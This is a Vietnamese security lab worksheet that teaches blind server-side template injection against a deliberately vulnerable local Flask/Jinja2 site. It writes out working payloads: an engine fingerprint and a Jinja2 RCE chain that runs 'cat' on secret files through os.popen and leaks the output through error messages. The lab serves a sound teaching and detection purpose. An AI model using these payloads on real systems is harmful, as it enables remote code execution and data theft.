# CP1 — Trinh sát, Fingerprint & Exfil (qua site MangaVerse)

## Sinh viên học được gì

- Vì sao một web "bình thường" (site đọc truyện **MangaVerse**) lại có thể **thực thi input của bạn như mã Jinja2** — chỉ vì ô tìm kiếm đưa chuỗi người dùng thẳng vào `render_template_string`.
- Cách **tự đi tìm điểm inject** kiểu CTF: site không gợi ý gì; bạn phải fuzz các ô nhập (search, bình luận) như khi dò SQLi, và nhận ra **trang lỗi 500** mới là kênh rò.
- Vì sao đây là **Blind SSTI**: render thành công thì server nuốt kết quả (không echo), chỉ khi **ép lỗi** thì dữ liệu (tên engine, nội dung file) mới lọt ra trong thông báo lỗi.

Kết thúc CP1 bạn phải trả lời được: *"trên một site trông vô hại, nhìn vào đâu để biết ô search đang chạy template engine, và vì sao phải làm nó LỖI mới đọc được flag?"*

---

## 1. Xác nhận lỗ hổng — điều kiện nào khiến site rò

Thứ cần xác nhận ở CP1 không phải "site bị hack", mà là **ô search phát một kênh lỗi mà nội dung của nó phụ thuộc input của bạn**. Ba tính chất phải đồng thời đúng, mỗi cái neo vào một chỗ trong `victim/app.py`:

| Điều kiện | Ở đâu | Vì sao cần |
| --- | --- | --- |
| Input được render như template | `victim/app.py` route `/render`: `render_template_string(content)` | Chuỗi bạn gõ ở ô search bị **thực thi** như mã Jinja2, không phải dữ liệu |
| Lỗi bị ném ra response | `victim/app.py`: `except … return f'<pre>Error: {str(e)}</pre>', 500` | `str(e)` biến exception (kèm dữ liệu) thành **kênh truyền tin** — "successful error" |
| Site im lặng (không hint) | FE MangaVerse: search render thẳng response server, không highlight/callout | Buộc bạn **tự recon**; "tell" duy nhất là trang lỗi 500 hiện ra |

Điểm mấu chốt để hiểu **vì sao "blind"**: khi render **thành công** (vd `{{ 7*'7' }}` = `'7777777'` hợp lệ trong Python) server trả **200** và **vứt** kết quả → bạn không thấy gì. Chỉ khi render **lỗi** (`{{ 7/'0' }}`) thì `str(e)` mới nhét thông tin vào body 500. Kênh khai thác = **lỗi**, không phải output.

Chuẩn bị để quan sát:

```bash
cd lab/lab01-successful-errors
./script.sh up            # dựng victim → http://localhost:5000/
```

> **Trinh sát trong trình duyệt.** Mở `http://localhost:5000/` → đây là site
> **MangaVerse** trông như thật (grid truyện, ô tìm kiếm). Không có nút "hack" nào.
> Nhiệm vụ recon: tìm mọi chỗ nhận input người dùng (ô **search** trên header, ô
> **"Xem trước bình luận"** ở trang chi tiết truyện) rồi **thử ký tự lạ** (`{`, `}`,
> `'`) xem chỗ nào "la lên". Ô search chính là bề mặt của CP1.

---

## 2. Payload — fingerprint rồi exfil qua ô search

"Payload" ở đây gõ thẳng vào **ô tìm kiếm** của MangaVerse (FE gửi ngầm tới `GET /render?content=…`). Chi tiết cơ chế xem `../guide.md` (Phase 1–2).

1. **Phân biệt success/error** (fingerprint):
   - Gõ `{{ 7*'7' }}` → trang kết quả bình thường (200, blind — không thấy gì đặc biệt).
   - Gõ `{{ 7/'0' }}` → **trang lỗi 500** hiện ra, body: `unsupported operand type(s) for /: 'int' and 'str'` → xác nhận **Python/Jinja2** (không phải PHP/Twig).
2. **Exfil file qua oracle `[].index(...)`** (ép `ValueError` nhét dữ liệu vào lỗi):
   - `{{ [].index(config.__class__.__init__.__globals__['os'].popen('cat /app/secret/flag_task2.txt').read()) }}` → 500, body chứa `FLAG{SSTI_BASIC…}`.
   - Đổi lệnh sang `cat /flag_rce.txt` → 500, body chứa `FLAG{RCE_0wn3d…}` (leo thang RCE).

Vì sao nó chạy: ô search không lọc gì và `str(e)` để ngỏ; `[].index(X)` không bao giờ thấy `X` trong list rỗng → Python ném `ValueError: '<X> is not in list>'`, và `<X>` chính là nội dung file bạn muốn đọc.

---

## 3. Kết quả — đọc raw response và nó chứng minh điều gì

Trang lỗi hiện **đúng như server trả về** (response thô, không được UI tô vẽ, flag **không** được bôi vàng — bạn phải tự soi):

```text
Error: 'FLAG{RCE_0wn3d_W3b_S3rv3r_v1a_SSTI}\n' is not in list
```

| Kiểm tra | PASS cần thấy | Chứng minh điều gì |
| --- | --- | --- |
| `{{ 7*'7' }}` | 200, không có trang lỗi | render thành công bị nuốt → đúng chất blind |
| `{{ 7/'0' }}` | 500 + `int' and 'str'` | backend là Python/Jinja2 |
| SSTI/RCE exfil | 500 + `FLAG{SSTI_BASIC…}` / `FLAG{RCE_0wn3d…}` | đọc được file tuỳ ý qua kênh lỗi |

**Kiểm chứng tự động** (không qua GUI):

```bash
./script.sh run
```
- [ ] `evidence/insecure/summary.json` → `engineLeaked:true`, `sstiLeak:true`, `rceLeak:true`, `errorLeaked:true`.

> **Muốn luyện có hướng dẫn?** Mở link **"Tài liệu lab"** kín đáo ở footer → trang
> `#/guide`: có console preset T1–T4, checklist chấm điểm, form nộp flag `/check/<task>`,
> và bước "Định vị/Hiểu" giải thích cơ chế. Trang này là *phụ trợ dạy học* — bản thân
> site MangaVerse vẫn là môi trường recon tự thân.

---

## Bài nộp và kết luận

Nộp ảnh trang lỗi 500 (từ ô search MangaVerse) cho thấy body rò `FLAG{SSTI_BASIC…}` và `FLAG{RCE_0wn3d…}`, kèm một câu kết **giải thích tại sao**: ô tìm kiếm đưa input vào `render_template_string` nên chuỗi của bạn được **thực thi** như Jinja2; render thành công bị nuốt (blind), nhưng `str(e)` biến mọi exception thành kênh rò, và `[].index(<data>)` ép `ValueError` nhét nội dung file vào chính thông báo lỗi trả về cho người dùng.

## Câu hỏi thảo luận
- Vì sao "successful errors" hoạt động dù server không render kết quả cho attacker?
- `[].index(x)` khác gì các oracle khác (ZeroDivision, KeyError) về khả năng nhét dữ liệu?
- Ở tầng log/detect: request nào là dấu hiệu bất thường? (payload chứa `{{`, tần suất 500 tăng đột biến trên `/render`).
